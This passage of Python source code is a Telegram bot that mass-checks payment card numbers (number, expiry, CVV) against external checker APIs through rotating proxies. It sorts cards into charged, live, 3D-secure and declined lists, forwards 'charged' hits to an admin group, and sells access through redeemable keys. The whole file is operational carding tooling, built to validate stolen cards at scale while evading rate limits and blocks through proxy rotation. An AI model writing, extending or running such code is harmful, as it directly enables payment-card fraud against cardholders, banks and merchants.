                    parse_mode=ParseMode.HTML,
                )
                if r["category"] == "CHARGED":
                    try:
                        await bot.pin_chat_message(chat_id, msg.message_id, disable_notification=True)
                    except Exception: pass
                    gc = STATE.get("admin_gc")
                    if gc:
                        try:
                            await bot.copy_message(int(gc), chat_id, msg.message_id)
                        except Exception: pass
            except Exception:
                log.exception("notify failed")

async def run_mass_check(bot: Bot, user_id: int, chat_id: int, cards: list[str], reply_to: Message):
    session = SESSIONS.get(user_id)
    if not session or not session.get("running"):
        log.warning(f"run_mass_check: no pre-lock for {user_id}"); return

    session.update({
        "cards": cards, "results": {}, "chat_id": chat_id, "user_id": user_id,
        "start": time.time(), "sid": gen_session_id(),
        "last_update": 0, "last_text": None,
        "round": 0, "purged_this_session": 0,
        "card_history": {},
    })

    try:
        proxies = STATE.get("alive_proxies", [])
        if not proxies:
            await reply_to.reply("No alive proxies. Add via /proxy."); return
        if not STATE.get("apis"):
            await reply_to.reply("No APIs configured."); return

        # Reset consecutive errors for fresh session
        for p in proxies:
            stats = STATE["proxy_stats"].setdefault(p, {"total": 0, "unknown": 0, "error": 0, "good": 0, "consec_error": 0})
            stats["consec_error"] = 0
        save_state()

        status_msg = await reply_to.reply(
            text=status_text(session, "Processing"),
            reply_markup=status_kb(session),
            parse_mode=ParseMode.HTML,
        )
        session["status_msg_id"] = status_msg.message_id

        attempt_map = {c: 0 for c in cards}

        async with aiohttp.ClientSession(
            connector=aiohttp.TCPConnector(limit=CONCURRENCY + RETRY_CONCURRENCY + 50, limit_per_host=0),
            timeout=aiohttp.ClientTimeout(total=API_TIMEOUT + 5),
        ) as http:
            pending = list(cards)
            round_idx = 0

            while pending and round_idx < MAX_ROUNDS:
                if session.get("cancel"):
                    log.info("cancelled"); break
                if time.time() - session["start"] > MAX_SESSION_SEC:
                    log.warning("wall-time cap"); break

                session["round"] = round_idx
                conc = CONCURRENCY if round_idx == 0 else RETRY_CONCURRENCY
                sem = asyncio.Semaphore(conc)
                log.info(f"=== ROUND {round_idx} — {len(pending)} cards (conc={conc}) ===")

                t_round_start = time.time()
                tasks = [process_one(http, session, c, sem, bot, chat_id, attempt_map, round_idx) for c in pending]
                await asyncio.gather(*tasks, return_exceptions=True)
                round_elapsed = time.time() - t_round_start

                if session.get("cancel"):
                    log.info("cancelled mid-round"); break

                try:
                    session["last_update"] = 0
                    text = status_text(session, "Processing")
                    await bot.edit_message_text(
                        chat_id=chat_id, message_id=session["status_msg_id"],
                        text=text, reply_markup=status_kb(session),
                        parse_mode=ParseMode.HTML,
                    )
                    session["last_text"] = text
                except Exception: pass

                removed = purge_dead_proxies()
                if removed:
                    session["purged_this_session"] += len(removed)
                    log.info(f"silent purge: {len(removed)} dead proxies")

                if not STATE.get("alive_proxies"):
                    await bot.send_message(chat_id, "All proxies purged — aborting."); break

                round_results = [session["results"].get(c, {}) for c in pending]
                err_count = sum(1 for r in round_results if r.get("error"))
                if (round_idx == 0 and len(pending) > 3
                        and err_count >= len(pending) * BAD_API_ERROR_RATE):
                    log.warning(f"Round 0: API error rate {err_count}/{len(pending)} — abort")
                    await bot.send_message(chat_id, f"Aborted — {err_count}/{len(pending)} API errors on round 0.")
                    break

                # Next pending: only cards that still need retry AND haven't hit attempt cap
                next_pending = []
                for c in pending:
                    if attempt_map.get(c, 0) >= MAX_ATTEMPTS: continue
                    r = session["results"].get(c)
                    if r and (r.get("stuck") or is_final(r)): continue
                    if needs_retry(r):
                        next_pending.append(c)

                log.info(f"=== ROUND {round_idx} END — {len(pending)} → {len(next_pending)} pending "
                         f"({round_elapsed:.1f}s) ===")

                if not next_pending:
                    log.info("clean — stopping"); break

                pending = next_pending
                round_idx += 1
                if round_idx > 0:
                    await asyncio.sleep(RETRY_DELAY)

    finally:
        session["running"] = False
        stopped = bool(session.get("cancel"))

        try:
            final_status = "Stopped" if stopped else "Completed"
            completed_text = status_text(session, final_status)
            try:
                await bot.edit_message_text(
                    chat_id=chat_id, message_id=session["status_msg_id"],
                    text=completed_text, reply_markup=status_kb(session),
                    parse_mode=ParseMode.HTML,
                )
            except Exception as e:
                log.warning(f"final edit failed: {e}")
                try:
                    await bot.send_message(chat_id, completed_text,
                                           reply_markup=status_kb(session),
                                           parse_mode=ParseMode.HTML)
                except Exception: log.exception("final send failed")

            if session.get("results"):
                try:
                    await bot.send_message(chat_id, summary_text(session, stopped=stopped),
                                           parse_mode=ParseMode.HTML)
                except Exception:
                    log.exception("summary failed")

                save_last_session(session)
                update_user_stats(user_id, session)
                await finalize_session(bot, session)

                if session.get("purged_this_session", 0) > 0:
                    await bot.send_message(
                        chat_id,
                        f"{session['purged_this_session']} dead proxies purged · "
                        f"{len(STATE['alive_proxies'])} alive",
                        parse_mode=ParseMode.HTML,
                    )
        except Exception:
            log.exception("completion failed")

async def finalize_session(bot: Bot, session: dict):
    chat_id = session["chat_id"]
    sid = session["sid"]

    body = build_session_file(session).encode("utf-8")
    await bot.send_document(
        chat_id=chat_id,
        document=BufferedInputFile(body, filename=f"SESSION_{sid}_CARDS.txt"),
        caption="Session overview", parse_mode=ParseMode.HTML,
    )

    for name, cat in [
        ("Charged.txt", "CHARGED"), ("Insufficient.txt", "LIVE"),
        ("3D.txt", "3D"), ("Declined.txt", "DECLINED"), ("Errors.txt", "ERROR"),
    ]:
        content = build_sub_file(session, cat)
        count = len([r for r in session["results"].values() if r.get("category") == cat])
        if count == 0 and cat in ("3D", "ERROR"): continue
        await bot.send_document(
            chat_id=chat_id,
            document=BufferedInputFile(content.encode("utf-8"), filename=name),
            caption=f"{name} → {count}", parse_mode=ParseMode.HTML,
        )

# ═══════════════════════════════════════════════════════════════
# BOT + ROUTER
# ═══════════════════════════════════════════════════════════════
bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp = Dispatcher()
router = Router()
dp.include_router(router)

@router.message(Command("start"))
async def cmd_start(m: Message):
    uid = m.from_user.id
    STATE["users"].setdefault(str(uid), {"access": is_admin(uid), "key": None, "username": ""})
    STATE["users"][str(uid)]["username"] = m.from_user.username or STATE["users"][str(uid)].get("username", "")
    save_state()
    img = STATE.get("welcome_image")
    if img:
        try:
            await m.answer_photo(photo=img, caption=welcome_text(), reply_markup=welcome_kb())
            return
        except Exception: pass
    await m.answer(welcome_text(), reply_markup=welcome_kb())

@router.message(Command("cmd"))
@router.message(Command("help"))
async def cmd_help(m: Message):
    if not has_access(m.from_user.id):
        await m.reply("No access. Use /redeem &lt;key&gt;."); return
    text = (
        "Commands\n━━━━━━━━━━━━━━━━━━━━━\n"
        "/sh cc|mm|yy|cvv — single CC\n"
        "/msh — mass check (reply to .txt or paste)\n"
        "/proxy — add proxies\n"
        "/chkpxy — validate proxies\n"
        "/rmpxy — wipe proxies\n"
        "/stop — stop session\n"
        "/stats — your stats\n"
        "/session — resend last files\n"
        "/top — top hits\n"
        "/redeem &lt;key&gt; — redeem access\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "Dev → Not found"
    )
    await m.reply(text)

@router.message(Command("redeem"))
async def cmd_redeem(m: Message):
    args = m.text.split(maxsplit=1)
    if len(args) < 2:
        await m.reply("Usage: <code>/redeem FUN-BOT-XXXXXXXX</code>"); return
    key = args[1].strip()
    kdata = STATE["keys"].get(key)
    if not kdata: await m.reply("Invalid key."); return
    if kdata.get("used"): await m.reply("Key already used."); return
    kdata["used"] = True
    kdata["owner"] = m.from_user.id
    uid = str(m.from_user.id)
    STATE["users"].setdefault(uid, {"access": False, "key": None, "username": ""})
    STATE["users"][uid]["access"] = True
    STATE["users"][uid]["key"] = key
    STATE["users"][uid]["username"] = m.from_user.username or STATE["users"][uid].get("username", "")
    save_state()
    await m.reply("Key redeemed. You now have access. Use /cmd.")

@router.message(Command("proxy"))
async def cmd_proxy(m: Message):
    if not has_access(m.from_user.id):
        await m.reply("No access."); return
    lines = []
    if m.reply_to_message and m.reply_to_message.document:
        try:
            file = await bot.get_file(m.reply_to_message.document.file_id)
            content = await bot.download_file(file.file_path)
            lines = content.read().decode("utf-8", errors="ignore").splitlines()
        except Exception as e:
            await m.reply(f"Failed: {e}"); return
    elif len(m.text.split(maxsplit=1)) > 1:
        lines = m.text.split(maxsplit=1)[1].splitlines()
    else:
        await m.reply("Send proxies one per line, or reply to a .txt file."); return
    proxies = [p.strip() for p in lines if p.strip()]
    if not proxies: await m.reply("No proxies found."); return
    STATE["proxies"] = proxies
    STATE["proxy_stats"] = {}
    save_state()
    await m.reply(f"Saved <b>{len(proxies)}</b> proxies. Running preflight...")
    asyncio.create_task(proxy_preflight_and_report(bot, m.chat.id, proxies))

async def proxy_preflight_and_report(bot: Bot, chat_id: int, proxies: list[str]):
    try:
        if not await check_egress():
            await bot.send_message(chat_id, "Preflight aborted — cannot reach validation endpoints."); return
        result = await check_proxies_batch(proxies)
        alive, dead, bad = result["alive"], result["dead"], result["bad_format"]
        STATE["alive_proxies"] = alive
        save_state()
        body = proxy_report_text(len(alive), len(dead), dead == 0 and bad == 0)
        if bad:
            sample = "\n".join(f"<code>{p[:60]}</code>" for p in bad[:3])
            body += f"\n\nBad format ({len(bad)})\n{sample}"
        if len(dead) == len(proxies) and not alive and not bad:
            sample = "\n".join(f"<code>{p[:60]}</code>" for p in proxies[:3])
            body += f"\n\nDebug — sample tested:\n{sample}"
        await bot.send_message(chat_id=chat_id, text=body)
    except Exception:
        log.exception("preflight failed")
        await bot.send_message(chat_id, "Preflight crashed — check Render logs.")

@router.message(Command("chkpxy"))
async def cmd_chkpxy(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    if not STATE["proxies"]: await m.reply("No proxies stored."); return
    await m.reply("Checking...")
    await proxy_preflight_and_report(bot, m.chat.id, STATE["proxies"])

@router.message(Command("rmpxy"))
async def cmd_rmpxy(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    STATE["proxies"] = []; STATE["alive_proxies"] = []; STATE["proxy_stats"] = {}
    save_state()
    await m.reply("All proxies removed.")

@router.message(Command("stop"))
async def cmd_stop(m: Message):
    sess = SESSIONS.get(m.from_user.id)
    if sess and sess.get("running"):
        sess["cancel"] = True
        await m.reply("Stopping...")
    else:
        await m.reply("Nothing running.")

@router.message(Command("sh"))
async def cmd_sh(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/sh cc|mm|yy|cvv</code>"); return
    card = normalize_card(args[1].strip())
    if not card: await m.reply("Invalid format."); return
    uid = m.from_user.id
    if SESSIONS.get(uid, {}).get("running"):
        await m.reply("Session running."); return
    SESSIONS[uid] = {"running": True, "cancel": False}
    asyncio.create_task(run_mass_check(bot, uid, m.chat.id, [card], m))

@router.message(Command("msh"))
async def cmd_msh(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    lines = []
    if m.reply_to_message and m.reply_to_message.document:
        try:
            file = await bot.get_file(m.reply_to_message.document.file_id)
            content = await bot.download_file(file.file_path)
            lines = content.read().decode("utf-8", errors="ignore").splitlines()
        except Exception as e:
            await m.reply(f"Failed: {e}"); return
    elif len(m.text.split(maxsplit=1)) > 1:
        lines = m.text.split(maxsplit=1)[1].splitlines()
    else:
        await m.reply("Send cards one per line, or reply to a .txt file."); return
    cards = [normalize_card(l) for l in lines]
    cards = [c for c in cards if c]
    if not cards: await m.reply("No valid cards."); return
    uid = m.from_user.id
    if SESSIONS.get(uid, {}).get("running"):
        await m.reply("Session running."); return
    SESSIONS[uid] = {"running": True, "cancel": False}
    asyncio.create_task(run_mass_check(bot, uid, m.chat.id, cards, m))

@router.message(Command("stats"))
async def cmd_stats(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    stats = STATE["user_stats"].get(str(m.from_user.id))
    if not stats: await m.reply("No sessions yet."); return
    total = stats.get("total_cards", 0)
    hits = stats.get("total_hits", 0)
    rate = f"{hits / total * 100:.2f}%" if total else "—"
    last = stats.get("last_at", 0)
    last_str = datetime.utcfromtimestamp(last).strftime("%Y-%m-%d %H:%M") if last else "—"
    text = (
        "Your Stats\n━━━━━━━━━━━━━━━━━━━━━\n"
        f"Sessions → {stats.get('sessions', 0)}\n"
        f"Cards → {total}\n"
        f"💎 Hits → {hits}\n"
        f"✅ Live → {stats.get('total_live', 0)}\n"
        f"⛨ 3D → {stats.get('total_3d', 0)}\n"
        f"Hit rate → {rate}\n"
        f"Best → {stats.get('best_session_hits', 0)} hits\n"
        f"Last → {last_str} UTC"
    )
    await m.reply(text)

@router.message(Command("session"))
async def cmd_session(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    last = LAST_SESSIONS.get(m.from_user.id)
    if not last: await m.reply("No previous session."); return
    for name, content in last["files"].items():
        if not content.strip(): continue
        await m.answer_document(
            BufferedInputFile(content.encode("utf-8"), filename=name),
            caption=name, parse_mode=ParseMode.HTML,
        )
    await m.reply(f"Resent {len(last['files'])} files from {last['sid']}.")

@router.message(Command("top"))
@router.message(Command("hits"))
async def cmd_top(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    last = LAST_SESSIONS.get(m.from_user.id)
    if not last: await m.reply("No previous session."); return
    hits = last.get("hits", [])
    if not hits: await m.reply("No hits in last session."); return
    lines = [f"Top Hits ({len(hits)})", "━━━━━━━━━━━━━━━━━━━━━"]
    for i, h in enumerate(hits[:20], 1):
        price = f"${h['price']} {h['currency']}" if h.get("price") != "?" else "N/A"
        lines.append(f"{i}. <code>{h['card']}</code>")
        lines.append(f"   {h['response']} · {price} · {h['gateway']}")
    if len(hits) > 20: lines.append(f"\n+{len(hits) - 20} more...")
    await m.reply("\n".join(lines))

# ─── ADMIN ────────────────────────────────────────────────────
@router.message(Command("panel"))
async def cmd_panel(m: Message):
    if not is_admin(m.from_user.id): return
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="Gen Key", callback_data="admin_genkey"),
         InlineKeyboardButton(text="List Keys", callback_data="admin_listkeys")],
        [InlineKeyboardButton(text="Add API", callback_data="admin_addapi"),
         InlineKeyboardButton(text="List APIs", callback_data="admin_listapis")],
        [InlineKeyboardButton(text="Set Admin GC", callback_data="admin_setgc"),
         InlineKeyboardButton(text="Set Image", callback_data="admin_setimage")],
        [InlineKeyboardButton(text="Users", callback_data="admin_users")],
        [InlineKeyboardButton(text="Backup", callback_data="admin_backup")],
        [InlineKeyboardButton(text="Close", callback_data="close")],
    ])
    await m.answer("Admin Panel", reply_markup=kb)

@router.message(Command("genkey"))
async def cmd_genkey(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    count = 1
    if len(args) > 1 and args[1].isdigit(): count = min(int(args[1]), 50)
    keys = []
    for _ in range(count):
        k = gen_key()
        STATE["keys"][k] = {"used": False, "owner": None, "created": int(time.time())}
        keys.append(k)
    save_state()
    out = "\n".join(f"<code>{k}</code>" for k in keys)
    await m.reply(f"Generated {count} key(s)\n{out}")

@router.message(Command("addapi"))
async def cmd_addapi(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/addapi https://endpoint.url/</code>"); return
    url = args[1].strip()
    if url not in STATE["apis"]:
        STATE["apis"].append(url); save_state()
    await m.reply(f"API added. Total: <b>{len(STATE['apis'])}</b>")

@router.message(Command("api"))
async def cmd_api(m: Message):
    if not is_admin(m.from_user.id): return
    if not STATE["apis"]: await m.reply("No APIs."); return
    lines = [f"{i+1}. <code>{u}</code>" for i, u in enumerate(STATE["apis"])]
    await m.reply("API Endpoints\n" + "\n".join(lines))

@router.message(Command("rmapi"))
async def cmd_rmapi(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/rmapi &lt;index or url&gt;</code>"); return
    arg = args[1].strip()
    if arg.isdigit():
        idx = int(arg) - 1
        if 0 <= idx < len(STATE["apis"]):
            removed = STATE["apis"].pop(idx); save_state()
            await m.reply(f"Removed <code>{removed}</code>")
        else: await m.reply("Index out of range.")
    else:
        if arg in STATE["apis"]:
            STATE["apis"].remove(arg); save_state()
            await m.reply(f"Removed <code>{arg}</code>")
        else: await m.reply("URL not found.")

@router.message(Command("laudapromax"))
async def cmd_gc(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/laudapromax -100xxxxxxxxxx</code>"); return
    try: gc_id = int(args[1].strip())
    except ValueError: await m.reply("Invalid chat id."); return
    STATE["admin_gc"] = gc_id; save_state()
    await m.reply(f"Admin GC: <code>{gc_id}</code>")

@router.message(Command("setimage"))
async def cmd_setimage(m: Message):
    if not is_admin(m.from_user.id): return
    if not m.reply_to_message or not m.reply_to_message.photo:
        await m.reply("Reply to a photo with /setimage"); return
    STATE["welcome_image"] = m.reply_to_message.photo[-1].file_id
    save_state()
    await m.reply("Image set.")

@router.message(Command("rmimage"))
async def cmd_rmimage(m: Message):
    if not is_admin(m.from_user.id): return
    STATE["welcome_image"] = None; save_state()
    await m.reply("Image removed.")

@router.message(Command("users"))
async def cmd_users(m: Message):
    if not is_admin(m.from_user.id): return
    users = STATE.get("users", {})
    if not users: await m.reply("No users."); return
    lines = [f"<code>{uid}</code> — access={info.get('access')}" for uid, info in list(users.items())[:50]]
    await m.reply("Users\n" + "\n".join(lines))

@router.message(Command("apiprobe"))
async def cmd_apiprobe(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/apiprobe cc|mm|yy|cvv</code>"); return
    card = normalize_card(args[1].strip())
    if not card: await m.reply("Invalid format."); return
    if not STATE["apis"]: await m.reply("No API."); return
    if not STATE["alive_proxies"]: await m.reply("No alive proxies."); return
    proxy = random.choice(STATE["alive_proxies"])
    cc, mm, yy, cvv = card.split("|")
    url = f"{STATE['apis'][0].rstrip('/')}/?{cc}|{mm}|{yy}|{cvv}&proxy={proxy}"
    await m.reply(f"Probing...\n<code>{url}</code>")
    try:
        async with aiohttp.ClientSession() as http:
            async with http.get(url, timeout=aiohttp.ClientTimeout(total=API_TIMEOUT)) as r:
                await m.reply(f"Status: {r.status}\nRaw:\n<code>{(await r.text())[:1000]}</code>")
    except Exception as e:
        await m.reply(f"Error: <code>{e}</code>")

@router.message(Command("pxystats"))
async def cmd_pxystats(m: Message):
    if not is_admin(m.from_user.id): return
    stats = STATE.get("proxy_stats", {})
    if not stats: await m.reply("No proxy stats."); return
    lines = ["Proxy Quality (top 20)\n━━━━━━━━━━━━━━━━━━━━━"]
    sorted_stats = sorted(stats.items(), key=lambda x: x[1].get("total", 0), reverse=True)[:20]
    for proxy, s in sorted_stats:
        total = s.get("total", 0)
        if total == 0: continue
        unk = int(s["unknown"] / total * 100)
        err = int(s["error"] / total * 100)
        good = int(s["good"] / total * 100)
        consec = s.get("consec_error", 0)
        flag = "❌" if consec >= PROXY_CONSEC_ERROR_LIMIT else ("⚠️" if consec >= 3 else "✅")
        lines.append(f"{flag} <code>{proxy_display(proxy)}</code> — total={total} good={good}% unk={unk}% err={err}% consec={consec}")
    await m.reply("\n".join(lines))

@router.message(Command("apistats"))
async def cmd_apistats(m: Message):
    if not is_admin(m.from_user.id): return
    if not STATE["apis"]:
        await m.reply("No APIs."); return
    lines = ["API Stats\n━━━━━━━━━━━━━━━━━━━━━"]
    for ep in STATE["apis"]:
        st = API_STATS.get(ep, {})
        calls = st.get("calls", 0)
        errors = st.get("errors", 0)
        rl = st.get("429", 0)
        cd = st.get("cooldown_until", 0)
        cd_str = f" (cooldown {int(cd - time.time())}s)" if cd > time.time() else ""
        err_pct = f"{errors / calls * 100:.1f}%" if calls else "—"
        lines.append(f"<code>{ep[:50]}</code>\n  calls={calls} errors={errors} ({err_pct}) 429s={rl}{cd_str}")
    await m.reply("\n".join(lines))

@router.message(Command("resetpxystats"))
async def cmd_resetpxystats(m: Message):
    if not is_admin(m.from_user.id): return
    STATE["proxy_stats"] = {}
    save_state()
    await m.reply("Proxy stats cleared.")

@router.message(Command("pxypurge"))
async def cmd_pxypurge(m: Message):
    if not is_admin(m.from_user.id): return
    removed = purge_dead_proxies()
    if not removed: await m.reply("No dead proxies."); return
    lines = [f"• {proxy_display(p)} — {r}" for p, r in removed]
    await m.reply(f"Purged {len(removed)}:\n" + "\n".join(lines[:20]))

# ─── BACKUP / RESTORE ────────────────────────────────────────
def build_backup_payload() -> dict:
    return {
        "bot": "FUN BOT", "version": 11,
        "exported_at": datetime.utcnow().isoformat() + "Z",
        "admin_id": ADMIN_ID,
        "state": {
            "apis": STATE.get("apis", []),
            "keys": STATE.get("keys", {}),
            "proxies": STATE.get("proxies", []),
            "alive_proxies": STATE.get("alive_proxies", []),
            "welcome_image": STATE.get("welcome_image"),
            "admin_gc": STATE.get("admin_gc"),
            "users": STATE.get("users", {}),
        },
    }

@router.message(Command("backup"))
async def cmd_backup(m: Message):
    if not is_admin(m.from_user.id): return
    payload = build_backup_payload()
    blob = json.dumps(payload, indent=2).encode("utf-8")
    stamp = datetime.utcnow().strftime("%Y%m%d_%H%M%S")
    filename = f"funbot_backup_{stamp}.json"
    summary = (
        f"Backup\n━━━━━━━━━━━━━━━━━━━━━\n"
        f"APIs: {len(payload['state']['apis'])}\n"
        f"Keys: {len(payload['state']['keys'])}\n"
        f"Proxies: {len(payload['state']['proxies'])}\n"
        f"Alive: {len(payload['state']['alive_proxies'])}\n"
        f"Users: {len(payload['state']['users'])}\n"
        f"Admin GC: <code>{payload['state']['admin_gc'] or '—'}</code>\n"
        f"Image: {'set' if payload['state']['welcome_image'] else '—'}"
    )
    await m.answer_document(document=BufferedInputFile(blob, filename=filename),
                            caption=summary, parse_mode=ParseMode.HTML)

@router.message(Command("restore"))
async def cmd_restore(m: Message):
    if not is_admin(m.from_user.id): return
    if not m.reply_to_message or not m.reply_to_message.document:
        await m.reply("Reply to backup JSON with <code>/restore</code>"); return
    doc = m.reply_to_message.document
    if not doc.file_name or not doc.file_name.endswith(".json"):
        await m.reply("Must be .json."); return
    try:
        file = await bot.get_file(doc.file_id)
        content = await bot.download_file(file.file_path)
        data = json.loads(content.read().decode("utf-8"))
    except Exception as e:
        await m.reply(f"Failed: <code>{e}</code>"); return
    if not isinstance(data, dict) or "state" not in data:
        await m.reply("Invalid backup."); return
    st = data["state"]
    if not isinstance(st, dict): await m.reply("Corrupt."); return
    restored = []
    for field, expected in [("apis", list), ("keys", dict), ("proxies", list),
                             ("alive_proxies", list), ("users", dict)]:
        if field in st and isinstance(st[field], expected):
            STATE[field] = st[field]; restored.append(f"{field}({len(st[field])})")
    if "welcome_image" in st: STATE["welcome_image"] = st["welcome_image"]
    if "admin_gc" in st: STATE["admin_gc"] = st["admin_gc"]
    save_state()
    await m.reply(f"Restore complete\nRestored: {', '.join(restored) or 'nothing'}")

# ─── CALLBACKS ───────────────────────────────────────────────
@router.callback_query(F.data == "menu_profile")
async def cb_profile(c: CallbackQuery):
    uid = c.from_user.id
    info = STATE["users"].get(str(uid), {})
    text = (
        f"Profile\n━━━━━━━━━━━━━━━━━━━━━\n"
        f"ID: <code>{uid}</code>\n"
        f"Access: {'Yes' if info.get('access') else 'No'}\n"
        f"Key: <code>{info.get('key') or '—'}</code>\n"
        f"Proxies: {len(STATE.get('proxies', []))}\n"
        f"APIs: {len(STATE.get('apis', []))}"
    )
    await c.message.edit_text(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="Back", callback_data="menu_back")]
    ]))
    await c.answer()

@router.callback_query(F.data == "menu_stats")
async def cb_stats(c: CallbackQuery):
    stats = STATE["user_stats"].get(str(c.from_user.id))
    if not stats:
        text = "Your Stats\n━━━━━━━━━━━━━━━━━━━━━\nNo sessions yet."
    else:
        total = stats.get("total_cards", 0)
        hits = stats.get("total_hits", 0)
        rate = f"{hits / total * 100:.2f}%" if total else "—"
        text = (
            f"Your Stats\n━━━━━━━━━━━━━━━━━━━━━\n"
            f"Sessions → {stats.get('sessions', 0)}\n"
            f"Cards → {total}\n"
            f"💎 Hits → {hits}\n"
            f"✅ Live → {stats.get('total_live', 0)}\n"
            f"⛨ 3D → {stats.get('total_3d', 0)}\n"
            f"Hit rate → {rate}\n"
            f"Best → {stats.get('best_session_hits', 0)} hits"
        )
    await c.message.edit_text(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="Back", callback_data="menu_back")]
    ]))
    await c.answer()

@router.callback_query(F.data == "menu_commands")
async def cb_commands(c: CallbackQuery):
    text = (
        "Commands\n━━━━━━━━━━━━━━━━━━━━━\n"
        "/sh cc|mm|yy|cvv — single\n/msh — mass check\n/proxy — add proxies\n"
        "/chkpxy — validate\n/rmpxy — remove\n/stop — stop session\n"
        "/stats — your stats\n/session — resend files\n/top — top hits\n"
        "/redeem &lt;key&gt; — redeem"
    )
    await c.message.edit_text(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="Back", callback_data="menu_back")]
    ]))
    await c.answer()

@router.callback_query(F.data == "menu_pricing")
async def cb_pricing(c: CallbackQuery):
    await c.message.edit_text(
        "Pricing\n━━━━━━━━━━━━━━━━━━━━━\nContact admin.\nDev → Not found",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="Back", callback_data="menu_back")]
        ]),
    )
    await c.answer()

@router.callback_query(F.data == "menu_dev")
async def cb_dev(c: CallbackQuery):
    await c.message.edit_text(
        "Dev\n━━━━━━━━━━━━━━━━━━━━━\nNot found.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="Back", callback_data="menu_back")]
        ]),
    )
    await c.answer()

@router.callback_query(F.data == "menu_support")
async def cb_support(c: CallbackQuery):
    await c.message.edit_text(
        "Support\n━━━━━━━━━━━━━━━━━━━━━\nContact admin.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="Back", callback_data="menu_back")]
        ]),
    )
    await c.answer()

@router.callback_query(F.data == "menu_back")
async def cb_back(c: CallbackQuery):
    try:
        if c.message.photo:
            await c.message.edit_caption(caption=welcome_text(), reply_markup=welcome_kb())
        else:
            await c.message.edit_text(welcome_text(), reply_markup=welcome_kb())
    except Exception:
        await c.message.answer(welcome_text(), reply_markup=welcome_kb())
    await c.answer()

@router.callback_query(F.data == "close")
async def cb_close(c: CallbackQuery):
    try: await c.message.delete()
    except Exception: pass
    await c.answer()

@router.callback_query(F.data == "sess_stop")
async def cb_sess_stop(c: CallbackQuery):
    sess = SESSIONS.get(c.from_user.id)
    if sess and sess.get("running"):
        sess["cancel"] = True
        await c.answer("Stopping...")
    else:
        await c.answer("Nothing running.")

@router.callback_query(F.data.startswith("sess_"))
async def cb_sess_view(c: CallbackQuery):
    sess = SESSIONS.get(c.from_user.id)
    if not sess: await c.answer("No active session."); return
    data = c.data
    results = [r for r in sess.get("results", {}).values() if is_final(r)]
    if data == "sess_all": group, label = results, "All"
    elif data == "sess_charged": group = [r for r in results if r["category"] == "CHARGED"]; label = "Charged"
    elif data == "sess_approved": group = [r for r in results if r["category"] in ("CHARGED", "LIVE")]; label = "Approved"
    else: await c.answer(); return
    if not group: await c.answer(f"No {label} cards yet."); return
    lines = [f"{label} ({len(group)})", ""]
    for r in group[:40]:
        lines.append(f"<code>{r['card']}</code> → {r['response']}")
    text = "\n".join(lines)
    if len(text) > 3800: text = text[:3800] + "\n..."
    await c.message.answer(text)
    await c.answer()

@router.callback_query(F.data == "admin_panel")
async def cb_admin_panel(c: CallbackQuery):
    if not is_admin(c.from_user.id):
        await c.answer("Not available.", show_alert=False); return
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="Gen Key", callback_data="admin_genkey"),
         InlineKeyboardButton(text="List Keys", callback_data="admin_listkeys")],
        [InlineKeyboardButton(text="Add API", callback_data="admin_addapi"),
         InlineKeyboardButton(text="List APIs", callback_data="admin_listapis")],
        [InlineKeyboardButton(text="Set Admin GC", callback_data="admin_setgc"),
         InlineKeyboardButton(text="Set Image", callback_data="admin_setimage")],
        [InlineKeyboardButton(text="Users", callback_data="admin_users")],
        [InlineKeyboardButton(text="Backup", callback_data="admin_backup")],
        [InlineKeyboardButton(text="Close", callback_data="close")],
    ])
    try: await c.message.edit_text("Admin Panel", reply_markup=kb)
    except Exception: await c.message.answer("Admin Panel", reply_markup=kb)
    await c.answer()

@router.callback_query(F.data == "admin_genkey")
async def cb_admin_genkey(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    k = gen_key()
    STATE["keys"][k] = {"used": False, "owner": None, "created": int(time.time())}
    save_state()
    await c.message.answer(f"<code>{k}</code>")
    await c.answer()

@router.callback_query(F.data == "admin_listkeys")
async def cb_admin_listkeys(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    keys = STATE.get("keys", {})
    if not keys: await c.answer("No keys."); return
    lines = [f"{'✅' if v.get('used') else '🟢'} <code>{k}</code>" for k, v in list(keys.items())[-30:]]
    await c.message.answer("Keys\n" + "\n".join(lines))
    await c.answer()

@router.callback_query(F.data == "admin_addapi")
async def cb_admin_addapi(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Send <code>/addapi https://endpoint.url/</code>")
    await c.answer()

@router.callback_query(F.data == "admin_listapis")
async def cb_admin_listapis(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    if not STATE["apis"]: await c.answer("No APIs."); return
    lines = [f"{i+1}. <code>{u}</code>" for i, u in enumerate(STATE["apis"])]
    await c.message.answer("APIs\n" + "\n".join(lines))
    await c.answer()

